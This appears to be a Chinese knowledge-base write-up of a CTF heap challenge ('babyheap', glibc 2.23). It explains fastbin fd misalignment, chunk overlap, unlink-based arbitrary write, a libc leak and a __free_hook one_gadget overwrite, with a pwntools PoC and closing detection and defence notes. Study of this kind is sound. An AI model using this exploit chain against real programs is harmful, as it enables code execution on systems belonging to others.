---
id: binary-pwn-heap-fixed-malloc-fastbin-misalign-overlap-unlink-freehook-onegadget
title: 固定大小 malloc 且无堆溢出的堆题（babyheap）：泄漏堆地址后 fastbin fd 指向堆内伪造 chunk 造错位重叠，改相邻 chunk size 为 0xa0 再伪造 chunk unlink 得任意写，unsorted 泄 libc 后 free_hook 打 onegadget
type: scenario
domain: binary
path: binary/pwn/heap
technique: fixed-malloc-fastbin-misalign-overlap-unlink-freehook-onegadget
tags:
- pwn
- heap
- unlink
- fastbin
- overlap
- misalign
- fake-chunk
- unsorted-bin
- libc-leak
- free-hook
- onegadget
- glibc-2.23
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1296
  verified_at: '2026-12-15T07:25:57+08:00'
  notes: 已对照原文与截图核对：Full RELRO/No PIE、固定大小 malloc、泄堆地址后 fastbin fd 指向堆内伪 chunk 错位、改 chunk1 size 0xa1、二次 fake chunk 自指 unlink、unsorted 泄 main_arena、__free_hook onegadget 均与原文 exp/截图一致；原文未标注受影响版本。
url: /docs/binary/pwn/heap/binary-pwn-heap-fixed-malloc-fastbin-misalign-overlap-unlink-freehook-onegadget/
draft: false
kb_aliases:
- babyheap
- 固定大小 malloc 堆题
- 堆块错位重叠
- fastbin 错位伪造 chunk
- 无堆溢出 unlink
- free_hook onegadget
---

## 一句话结论

固定大小 malloc、限制申请数量与编辑次数且**没有堆溢出**的菜单题，只要能用 show 泄出堆地址，就可以把 fastbin 里 freed chunk 的 fd 改到堆内某个「伪 chunk 头」（size=0x31 的错位地址）上：两次 malloc 得到重叠块后可改写相邻 chunk 的 size（0x30→0xa0，大于 fastbin），再连续申请 0x60 垃圾块/构造第二个 fake chunk（fd/bk 取全局数组槽-0x18/-0x10 自指），free 触发向前合并 unlink 把全局指针改成数组槽位置，实现「泄露 libc（unsorted）+ 任意写」，最后把 `__free_hook` 写成 onegadget。

## 原理

- **保护与限制**：checksec 为 Full RELRO（GOT 不可写，改打 `__free_hook`）、Canary、NX、No PIE。菜单：1 malloc(index, content)、2 edit(index, content)（**只能编辑 3 次**）、3 puts(index)、4 free(index)、5 exit；只能申请 10 个堆块，malloc 为固定大小（无 size 参数）。
- **泄堆地址（free 顺序）**：`malloc(0,*); malloc(1,*); free(1); free(0); puts(0)` —— fastbin 是 LIFO，先 free(1) 再 free(0) 后 chunk0 的 fd 指向 chunk1 的地址；`puts(0)` 把 fd 当字符串打出来，读 4 字节即得 `u64(rc(4).ljust(8,'\x00')) - 0x30` 得到堆基址（free 顺序反过来则 fd 可能低字节为 0 被截断）。
- **fastbin 错位造重叠**：`edit(0, p64(heap_addr+0x20) + p64(0) + p64(0) + p64(0x31))` —— 把 freed chunk0 的 fd 指到 `heap+0x20`，并在该处写一个 `size=0x31` 的伪 chunk 头（`heap+0x20` 的 prev_size=0，`heap+0x28` 的 size=0x31）。fastbin 0x30 链变成 `chunk0 → heap+0x20`；连做两次 malloc：第一次弹出 chunk0，第二次返回「伪 chunk」，其用户指针恰好落在下一块 chunk1 的 chunk 头附近，于是可**下溢改写 chunk1 的 size**：`malloc(7, p64(0)+p64(0xa1))` 把 chunk1 的 prev_size/size 改成 0/0xa1（原 0x31 → 0xa1，0xa0 的已 free 块）。
- **凑空间并造第二个 fake chunk**：chunk1 变成 0xa0 后仍是 fastbin 状态，需要继续申请 0x60 的垃圾块（`malloc(2/3,...)` 占位）+ 一个新块 chunk4（`0x30+0x60+0x10 = 0xa0` 刚好填满扩大的区域）。在 chunk4 用户数据里写第二个 fake chunk：`p64(0)+p64(0x31)+p64(FD)+p64(BK)`，其中 `FD = 0x602080-0x18`、`BK = 0x602080-0x10`（0x602080 是全局数组存 chunk4 指针的槽，`*(0x602080)=chunk4 用户地址=P`）；再 `malloc(5, p64(0x30)+p64(0x30))` 设置后续块的 prev_size/size（0x30，为 unlink 的合并条件准备）。
- **unlink 检查自指**：`free(1)` 触发与伪 chunk 的**向前合并**（0xa0+0x30=0xd0 进 unsorted bin）。unlink 校验 `FD->bk == P && BK->fd == P`：`FD+0x18 = 0x602080`、`BK+0x10 = 0x602080`，两处都是那个保存 P 的槽，检查通过；`unlink` 写回后 `*(0x602080) = 0x602068`——全局数组的 chunk4 槽被改成数组内前一个槽的地址（即 `heap[1]` 槽 0x602068）。
- **泄露与任意写**：此时 `heap[4]` 指向 `heap[1]` 槽——`edit(4, p64(free_hook)+'\n')` 写成 `heap[1]=__free_hook`；之后 `edit(1, p64(onegadget)+'\n')` 即写 `__free_hook = onegadget`；`free(2)` 触发 `__free_hook` 得 shell。
- **libc 泄露**：合并出的 0xd0 unsorted chunk 的 fd/bk 指向 main_arena，`puts(1)` 读出后 `main_arena = leak - 88`，`libc_base = (main_arena & 0xfffffffff000) - 0x3c4000`，再算 `one_gadget = libc_base + 0x4526a` 与 `__free_hook`。

## 触发条件

- 固定大小 malloc 的菜单堆题，无堆溢出但存在可在 free 后读取内容的 show（或等价泄露）→ 可泄堆地址；可对 freed chunk 做有限次 edit（本例 3 次）。
- 能通过 fastbin fd 指向堆内自造「伪 chunk 头」让 malloc 返回错位指针（错位地址处 size 字段值可行，如 0x31）。
- glibc 为旧版本（无 tcache safe-linking、无 2.29+ 的 prev_size 一致性校验），unlink 检查可被 fd/bk 自指绕过。
- 全局数组（heap[ ]）地址固定（No PIE）且槽位 `*(ptr) == P`；`__free_hook` 存在可写（Full RELRO 下仍可写）。

## 利用步骤

1. `malloc(0,'aaaaaaaa\n')`、`malloc(1,'bbbbbbbb\n')`；先 `free(1)` 再 `free(0)`；`puts(0)` 读出 fd（chunk1 地址），`heap_addr = u64(rc(4).ljust(8,'\x00')) - 0x30`。
2. `edit(0, p64(heap_addr+0x20) + p64(0) + p64(0) + p64(0x31))`：chunk0 的 fd 指向堆内伪 chunk（size=0x31）。
3. `malloc(6,'aaa\n')` 弹出 chunk0；`malloc(7, p64(0)+p64(0xa1)+'\n')` 返回伪 chunk，并把 chunk1 的 size 改成 0xa1（gdb：chunk1 size 0xa0，状态 Freed）。
4. `malloc(2,'cccccccc\n')`、`malloc(3,'dddddddd\n')`（0x60 的垃圾块占位）；`FD=0x602080-0x18`、`BK=0x602080-0x10`；`malloc(4, p64(0)+p64(0x31)+p64(FD)+p64(BK))`；`malloc(5, p64(0x30)+p64(0x30)+'\n')`。
5. `free(1)` 触发向前合并 unlink（0xa0+0x30=0xd0 进 unsorted bin）；`puts(1)` 读出 main_arena 指针：`main_arena = u64(rc(6).ljust(8,'\x00')) - 88`；`libc_base = (main_arena & 0xfffffffff000) - 0x3c4000`；`onegadget = libc_base + 0x4526a`；`free_hook = libc_base + libc.symbols['__free_hook']`。
6. `edit(4, p64(free_hook)+'\n')`（heap[4] 已指向 heap[1] 槽 → heap[1]=__free_hook）；`edit(1, p64(onegadget)+'\n')`；`free(2)` 触发 `__free_hook` 得 shell（原文截图 `ls` 成功）。

## PoC

```python
# 原文 exp 关键片段（amd64, Full RELRO, No PIE）
malloc(0, 'aaaaaaaa\n'); malloc(1, 'bbbbbbbb\n')
free(1); free(0)
puts(0)
heap_addr = u64(rc(4).ljust(8, '\x00')) - 0x30

edit(0, p64(heap_addr + 0x20) + p64(0) + p64(0) + p64(0x31))
malloc(6, 'aaa\n')
malloc(7, p64(0) + p64(0xa1) + '\n')      # 把 chunk1 size 改成 0xa1
malloc(2, 'cccccccc\n'); malloc(3, 'dddddddd\n')

FD = 0x602080 - 24
BK = 0x602080 - 16
malloc(4, p64(0) + p64(0x31) + p64(FD) + p64(BK))
malloc(5, p64(0x30) + p64(0x30) + '\n')
free(1)                                   # 向前合并 unlink
puts(1)
main_arena = u64(rc(6).ljust(8, '\x00')) - 88
libc_base = (main_arena & 0xfffffffff000) - 0x3c4000
onegadget = libc_base + 0x4526a
free_hook = libc_base + libc.symbols['__free_hook']
edit(4, p64(free_hook) + '\n')
edit(1, p64(onegadget) + '\n')
free(2)                                   # __free_hook(one_gadget)
```

## 变体与关联

- 同 HEVD/其它 unlink 检查自指：[[binary-pwn-heap-bamboobox-change-overflow-unlink-global-ptr-got-onegadget]]（靠堆溢出改 chunk 头）、[[binary-pwn-heap-offbyone-unlink-check-bypass-descptr-rewrite-arb-rw-freehook-system]]（off-by-one 清 PREV_INUSE）、[[binary-pwn-heap-size-zero-underflow-read-loop-unlink-got]]。
- 同名题的其它版本/解法：[[binary-pwn-heap-glibc227-tcache-counts-force-unsorted-leak-freehook-onegadget]]（glibc 2.27 tcache counts 伪满）、[[binary-pwn-heap-glibc238-offby-null-largebin-tcache-perthread-stdout-stack-rop]]（2.38）——本题是「无堆溢出、fastbin 错位重叠 + unlink」的旧版题型。
- 其它 fastbin/重叠思路：[[binary-pwn-heap-chunk-extend-size-overlap-unsorted-leak-fastbin-malloc-hook]]、[[binary-pwn-heap-fastbin-smallbin-prev-inuse-free-overlapping]]。
- 变体：错位地址可放在 chunk 内其它能凑出合法 size 的位置；若可编辑次数更少，可一次 edit 同时改 fd + 伪 chunk 头；收尾也可打 `__malloc_hook`。
- 边界：有 tcache（2.26+）时 0x30 块先入 tcache、fastbin 错位不成立，需要换打法；开启 safe-linking（2.32+）fd 不能直接写明文地址；Full RELRO 下只能打 hook/FSOP；原文未在本地复跑。

## 检测与防御

- 修复：free 后置空并禁止对已释放块 edit；`checksec`/编译：仅靠 PIE/ASLR 不足，需开启 tcache（高版本）+ safe-linking + Full RELRO + 版本升级；`__free_hook` 在新版已移除。
- 检测信号：fastbin 链表 fd 指向堆内非 chunk 对齐的错位地址（如 heap+0x20）；chunk 头 size 在运行期由 0x31 变为 0xa1；全局指针数组槽被改成指针数组内部的地址（0x602068）；`__free_hook` 被写入 libc 中 one_gadget 偏移。
- 加固：使用带检查的 glibc；`malloc_printerr` 告警 "corrupted double-linked list"；启用 tcache 与 safe-linking；限制菜单 edit 次数只是弱限制（可被 unlink 改写计数字段）。
